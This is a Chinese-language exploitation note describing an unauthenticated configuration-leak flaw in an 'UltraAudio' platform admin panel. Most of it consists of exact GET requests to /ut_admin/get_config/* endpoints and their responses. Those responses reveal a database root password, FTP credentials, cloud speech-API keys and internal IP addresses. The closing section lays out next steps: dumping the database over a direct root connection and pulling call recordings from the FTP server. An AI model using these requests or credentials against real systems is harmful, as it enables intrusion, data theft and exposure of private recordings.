# UltraAudio /ut_admin/get_config/* 全系列非预期配置泄露

## 前置条件
- 目标指纹：GET http://TARGET:6062/ → 200，title「UltraAudio 平台管理」，Layui 前端（13.8KB index），登录页 views/login/login.html。
- 原理：登录成功仅 `setLookie("callthink_admin_login_uid", ...)` 写入 localStorage；index.html 仅靠前端 `$.get("/ut_admin/check_online/"+localStorage uid)` 判断在线。服务端对 `/ut_admin/get_config/*` 系列不做会话校验，cookie 值任意（甚至可不带）。

## 复现请求（按序）
1) 数据库 root 凭据：
GET http://TARGET:6062/ut_admin/get_config/DataBase
Cookie: callthink_admin_login_uid=admin
→ {"ret":"OK","data":"{\"logSql_len\":\"1\",\"data_base\":\"TALENTEL_LOG_874\",\"data_host\":\"172.17.70.144:18306:mysql\",\"data_uid\":\"root\",\"data_pwd\":\"UltraTel@5266\"}","cmd":"cti_config"}

2) FTP 凭据与录音目录：
GET http://TARGET:6062/ut_admin/get_config/ftpClient
→ {"ftpHost":"172.17.70.143:21","ftpUser":"uftp","ftpPwd":"ultratel","ftpPath":"/home/ToneThink/FS_CDR/recwav"}

3) 多云 ASR 密钥组：
GET http://TARGET:6062/ut_admin/get_config/asrConfig
→ 讯飞/百度/阿里/京东 APP_ID/SECRET_KEY 全套（含 QX_LOCAL-APP_KEY=UltraTel@5266 等弱值/default 值）

4) 同样无鉴权可读：get_config/DataBase_center、get_config/get_Module、get_config/ShowDebug、get_config/Transmit_Info、get_config/config

## 判据
- 返回 {"ret":"OK","data":"{...}"} 且含 data_pwd/ftpPwd/APP_SECRET 等敏感字段 = 命中。
- 对照组：POST /ut_admin/login (user_login=admin&user_pass=<base65>) → "对不起，您输入的验证码有误，还有6次机会！"（登录通道有验证码+锁定，配置接口零鉴权）。

## 证伪条件
若 get_config 无 cookie 返回 401/跳登录页则不成立（实测均 ret:OK）。

## 失败常见原因
- 端口不对：本栈常见 6062（UltraAudio），勿与 UltraCRM 的 28080/8080 混淆。
- 只测了 /ut_admin/login 以为全站有验证码就放弃——鉴权断层只在 get_config 系列。

## 后续价值
- 内网拓扑：172.17.70.x 段（MySQL 144:18306 / FTP 143:21）。
- DB root 直连可拖 TALENTEL_LOG_874；FTP 为录音文件层（/home/ToneThink/FS_CDR/recwav）。